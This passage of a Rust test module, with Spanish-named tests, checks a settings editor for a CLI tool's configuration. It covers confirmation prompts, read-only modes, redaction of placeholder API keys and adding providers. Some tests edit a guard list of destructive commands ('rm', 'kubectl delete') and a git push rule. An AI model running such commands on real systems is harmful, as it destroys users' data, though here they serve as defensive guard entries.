            &Ask::no("cancelled"),
            &path(),
            "logging.level",
            &json!("debug"),
        )
        .unwrap();
        assert!(!out.changed);
        assert!(cli.writes().is_empty());
    }

    #[test]
    fn el_fallo_de_la_cli_se_enseña_tal_cual_y_sin_secretos() {
        let cli = FakeCli::new(sample_raw());
        *cli.fail_set.borrow_mut() = Some(CliError::Failed {
            stderr: "La config no es válida:\n  - provider.providers.nube.apiKey: sk-NUEVA-SECRETA no vale\n".into(),
        });
        let err = apply_set(
            &cli,
            &Ask::yes(),
            &path(),
            "provider.providers.nube.apiKey",
            &json!("sk-NUEVA-SECRETA"),
        )
        .unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Rejected);
        assert!(err.message.contains("La config no es válida"));
        assert!(err.message.contains("sigue como estaba"));
        assert!(!err.message.contains("NUEVA-SECRETA"));
        // Un fallo de un campo normal sí se enseña entero.
        let cli = FakeCli::new(json!({}));
        *cli.fail_set.borrow_mut() = Some(CliError::Failed {
            stderr: "logging.level: Invalid enum value".into(),
        });
        let err =
            apply_set(&cli, &Ask::yes(), &path(), "logging.level", &json!("warn")).unwrap_err();
        assert!(err.message.contains("Invalid enum value"));
    }

    #[test]
    fn un_plazo_agotado_no_afirma_que_se_escribio_ni_que_no() {
        let cli = FakeCli::new(json!({}));
        *cli.fail_set.borrow_mut() = Some(CliError::Timeout);
        let err =
            apply_set(&cli, &Ask::yes(), &path(), "logging.level", &json!("warn")).unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Unknown);
    }

    #[test]
    fn cli_ausente_vieja_o_rota_deja_el_editor_en_solo_lectura() {
        let cases: Vec<(CliError, &str, &str)> = vec![
            (CliError::NotFound, "missing", "No se encuentra la CLI"),
            (
                CliError::Failed {
                    stderr: "error: unknown option '--global'".into(),
                },
                "outdated",
                "actualiza la CLI",
            ),
            (
                CliError::Failed {
                    stderr: "error: too many arguments for 'config'.".into(),
                },
                "outdated",
                "actualiza la CLI",
            ),
            (
                CliError::Failed {
                    stderr: "/x/.stratumrc.json no es un JSON válido (línea 1)".into(),
                },
                "broken",
                "JSON válido",
            ),
            (CliError::Timeout, "broken", "no contestó"),
        ];
        for (error, cli_state, text) in cases {
            let cli = FakeCli::new(json!({ "logging": { "level": "debug" } }));
            *cli.list_error.borrow_mut() = Some(error);
            let view = load_view(&cli, &path());
            assert_eq!(view.state, "readOnly");
            assert_eq!(view.cli, cli_state);
            assert!(
                view.reason.as_deref().unwrap().contains(text),
                "{:?}",
                view.reason
            );
            // Y escribir es imposible: ni se intenta.
            let err =
                apply_set(&cli, &Ask::yes(), &path(), "logging.level", &json!("warn")).unwrap_err();
            assert_eq!(err.kind, CommandErrorKind::Rejected);
            assert!(cli.writes().is_empty());
        }
    }

    #[test]
    fn una_salida_que_no_se_entiende_cuenta_como_cli_vieja() {
        struct Odd(&'static str);
        impl CliRunner for Odd {
            fn run(&self, _: &[&str], _: Option<&str>) -> Result<CliOutput, CliError> {
                Ok(CliOutput {
                    stdout: self.0.into(),
                })
            }
        }
        for stdout in [
            "",
            "no es json",
            "{}",
            r#"{"format":2,"raw":{},"defaults":{}}"#,
            r#"{"format":1}"#,
        ] {
            assert_eq!(load_view(&Odd(stdout), &path()).cli, "outdated", "{stdout}");
        }
    }

    #[test]
    fn un_fichero_de_un_stratum_mas_nuevo_no_se_edita() {
        let mut cli = FakeCli::new(json!({ "schemaVersion": 99 }));
        cli.writable = false;
        let view = load_view(&cli, &path());
        assert_eq!(view.state, "readOnly");
        assert_eq!(view.cli, "newer");
        let err =
            apply_set(&cli, &Ask::yes(), &path(), "logging.level", &json!("warn")).unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Rejected);
        assert!(cli.writes().is_empty());
    }

    #[test]
    fn solo_se_editan_providers_y_entornos_que_existen() {
        let cli = FakeCli::new(sample_raw());
        let err = apply_set(
            &cli,
            &Ask::yes(),
            &path(),
            "provider.providers.fantasma.model",
            &json!("x"),
        )
        .unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Invalid);
        let err = apply_set(
            &cli,
            &Ask::yes(),
            &path(),
            "environments.nuevo.tier",
            &json!("staging"),
        )
        .unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Invalid);
        let err = apply_set(
            &cli,
            &Ask::yes(),
            &path(),
            "provider.default",
            &json!("fantasma"),
        )
        .unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Invalid);
        assert!(cli.writes().is_empty());
        apply_set(
            &cli,
            &Ask::yes(),
            &path(),
            "provider.default",
            &json!("local"),
        )
        .unwrap();
    }

    // --- Listas y mapas (`settings_lists.rs`) ---------------------------------------------

    #[test]
    fn una_lista_se_confirma_siempre_y_se_escribe_entera() {
        let cli = FakeCli::new(sample_raw());
        let op = json!({ "guard": "gitPush", "action": "block" });
        let no = Ask::no("cancelled");
        apply_set(&cli, &no, &path(), "tools.guardedCommands", &op).unwrap_err();
        assert!(cli.writes().is_empty());
        let seen = no.seen.borrow()[0].clone();
        assert_eq!(seen.old.as_deref(), Some("git push: confirmar"));
        assert_eq!(seen.new.as_deref(), Some("git push: bloquear"));
        let out = apply_set(&cli, &Ask::yes(), &path(), "tools.guardedCommands", &op).unwrap();
        assert!(out.changed);
        assert_eq!(
            cli.writes(),
            [(
                "tools.guardedCommands".to_string(),
                json!({ "gitPush": "block" }).to_string()
            )]
        );
        // Aflojar ni llega a preguntar.
        let ask = Ask::yes();
        let op = json!({ "guard": "gitPush", "action": "confirm" });
        apply_set(&cli, &ask, &path(), "tools.guardedCommands", &op).unwrap_err();
        assert!(ask.seen.borrow().is_empty());
        assert_eq!(cli.writes().len(), 1);
    }

    #[test]
    fn si_la_lista_cambia_mientras_se_confirma_no_se_pisa() {
        let cli = FakeCli::new(json!({}));
        let tamper = || {
            *cli.raw.borrow_mut() = json!({ "tools": { "destructivePatterns": ["rm", "otro"] } });
        };
        let mut ask = Ask::yes();
        ask.meanwhile = Some(&tamper);
        let op = json!({ "add": "kubectl delete" });
        let err = apply_set(&cli, &ask, &path(), "tools.destructivePatterns", &op).unwrap_err();
        assert!(err.message.contains("cambió mientras confirmabas"));
        assert!(cli.writes().is_empty());
    }

    #[test]
    fn un_texto_a_ocultar_no_sale_en_la_ventana_en_la_vista_ni_en_un_error() {
        let cli = FakeCli::new(sample_raw());
        let ask = Ask::yes();
        let op = json!({ "value": "NUEVA \"SECRETA\"", "reason": "proyecto" });
        let key = "tools.redaction.extraPatterns";
        *cli.fail_set.borrow_mut() = Some(CliError::Failed {
            stderr: r#"no vale: [{"value":"RED-SECRETA-5"},{"value":"NUEVA \"SECRETA\""}]"#.into(),
        });
        let err = apply_set(&cli, &ask, &path(), key, &op).unwrap_err();
        assert!(!err.message.contains("SECRETA"), "{}", err.message);
        let out = apply_set(&cli, &ask, &path(), key, &op).unwrap();
        let shown = format!(
            "{:?} {}",
            ask.seen.borrow(),
            serde_json::to_string(&out).unwrap()
        );
        assert!(
            !shown.contains("SECRETA-5") && !shown.contains("NUEVA"),
            "{shown}"
        );
        assert!(shown.contains("[redacted: proyecto]"));
        // Va por la entrada estándar, con lo que ya había.
        let written = cli.writes().last().unwrap().1.clone();
        assert!(written.contains("RED-SECRETA-5") && written.contains("NUEVA"));
        assert!(!format!(
            "{:?}",
            cli.calls.borrow().iter().map(|c| &c.0).collect::<Vec<_>>()
        )
        .contains("NUEVA"));
    }

    #[test]
    fn con_una_cli_que_no_dice_sus_guardas_esa_lista_se_bloquea() {
        let view = build_view(&json!({}), &defaults(), "/x", None);
        let field = |path: &str| {
            let mut all = view.sections.iter().flat_map(|s| &s.fields);
            all.find(|f| f.path == path).unwrap().clone()
        };
        let guards = field("tools.guardedCommands");
        assert!(guards.collection.is_none() && guards.locked.unwrap().contains("actualízala"));
        let patterns = field("tools.destructivePatterns");
        assert!(patterns.locked.is_none() && patterns.is_default && !patterns.resettable);
    }

    #[test]
    fn plazos_cache_y_modelos_de_un_provider() {
        let mut raw = sample_raw();
        raw["provider"]["providers"]["local"]["timeouts"] = json!({ "idleMs": 5 });
        raw["provider"]["providers"]["local"]["models"] =
            json!({ "qwen3.6": { "vision": { "coordinates": "pixels" } } });
        let view = build_view(&raw, &defaults(), "/x", None);
        let local = view.providers.iter().find(|p| p.alias == "local").unwrap();
        assert_eq!(
            local.advanced,
            BTreeMap::from([("timeouts.idleMs".to_string(), json!(5))])
        );
        assert!(serde_json::to_string(&local.models)
            .unwrap()
            .contains("qwen3.6"));
        let names: Vec<_> = view
            .provider_fields
            .iter()
            .map(|f| f.name.as_str())
            .collect();
        assert!(
            names.contains(&"cache.cacheKey")
                && names.contains(&"models")
                && names.contains(&"baseUrl")
        );

        let cli = FakeCli::new(raw);
        let ask = Ask::yes();
        apply_set(
            &cli,
            &ask,
            &path(),
            "provider.providers.local.cache.cacheKey",
            &json!(true),
        )
        .unwrap();
        assert_eq!(ask.seen.borrow().len(), 1);
        let op = json!({ "set": { "id": "org/otro.1", "contextWindow": 8192, "vision": null } });
        apply_set(&cli, &ask, &path(), "provider.providers.local.models", &op).unwrap();
        assert_eq!(ask.seen.borrow()[1].label, "Ajustes por modelo · local");
        let models = cli.raw.borrow()["provider"]["providers"]["local"]["models"].clone();
        assert_eq!(models["org/otro.1"], json!({ "contextWindow": 8192 }));
        assert!(models["qwen3.6"].is_object());
        // Un provider que no existe no se crea por aquí.
        assert!(apply_set(&cli, &ask, &path(), "provider.providers.nadie.models", &op).is_err());
    }

    // --- Añadir un provider -----------------------------------------------------------------

    fn new_provider(alias: &str) -> NewProvider {
        NewProvider {
            alias: alias.into(),
            base_url: "https://api.example/v1".into(),
            api_key: "sk-PROVIDER-NUEVO-SECRETO".into(),
            model: "m1".into(),
            make_default: true,
        }
    }

    #[test]
    fn añadir_un_provider_confirma_sin_la_clave_y_lo_deja_por_defecto() {
        let cli = FakeCli::new(sample_raw());
        let ask = Ask::yes();
        let out = apply_add_provider(&cli, &ask, &path(), &new_provider("otro")).unwrap();
        assert!(out.changed);
        let shown = serde_json::to_string(&*ask.seen.borrow()).unwrap();
        assert!(!shown.contains("SECRETO"));
        assert!(shown.contains("otro"));
        let writes = cli.writes();
        assert_eq!(writes[0].0, "provider.providers.otro");
        assert!(
            writes[0].1.contains("openai-compatible")
                && writes[0].1.contains("PROVIDER-NUEVO-SECRETO")
        );
        assert_eq!(
            writes[1],
            ("provider.default".to_string(), "\"otro\"".to_string())
        );
        assert!(!serde_json::to_string(&out)
            .unwrap()
            .contains("PROVIDER-NUEVO"));
    }

    #[test]
    fn el_primer_provider_se_crea_con_su_default_de_una_vez() {
        let cli = FakeCli::new(json!({}));
        apply_add_provider(&cli, &Ask::yes(), &path(), &new_provider("uno")).unwrap();
        let writes = cli.writes();
        assert_eq!(writes.len(), 1);
        assert_eq!(writes[0].0, "provider");
        let block: Value = serde_json::from_str(&writes[0].1).unwrap();
        assert_eq!(block["default"], json!("uno"));
        assert_eq!(
            block["providers"]["uno"]["baseUrl"],
            json!("https://api.example/v1")
        );
    }

    #[test]
    fn añadir_un_provider_sin_confirmar_no_escribe_y_un_alias_repetido_se_rechaza() {
        let cli = FakeCli::new(sample_raw());
        let err = apply_add_provider(&cli, &Ask::no("cancelled"), &path(), &new_provider("otro"))
            .unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::NotConfirmed);
        assert!(cli.writes().is_empty());
        let err =
            apply_add_provider(&cli, &Ask::yes(), &path(), &new_provider("nube")).unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Invalid);
        for alias in ["con punto.x", "", "a/b", "-x"] {
            let err =
                apply_add_provider(&cli, &Ask::yes(), &path(), &new_provider(alias)).unwrap_err();
            assert_eq!(err.kind, CommandErrorKind::Invalid, "{alias:?}");
        }
        let mut bad = new_provider("ok");
        bad.base_url = "ftp://x".into();
        assert!(apply_add_provider(&cli, &Ask::yes(), &path(), &bad).is_err());
        assert!(cli.writes().is_empty());
    }

    #[test]
    fn un_provider_que_aparece_mientras_se_confirma_no_se_pisa() {
        let cli = FakeCli::new(sample_raw());
        let tamper = || {
            let mut raw = cli.raw.borrow_mut();
            raw["provider"]["providers"]["otro"] =
                json!({ "type": "openai-compatible", "baseUrl": "http://x" });
        };
        let ask = Ask {
            answer: Ok(()),
            seen: RefCell::new(Vec::new()),
            meanwhile: Some(&tamper),
        };
        let err = apply_add_provider(&cli, &ask, &path(), &new_provider("otro")).unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Rejected);
        assert!(cli.writes().is_empty());
    }
}
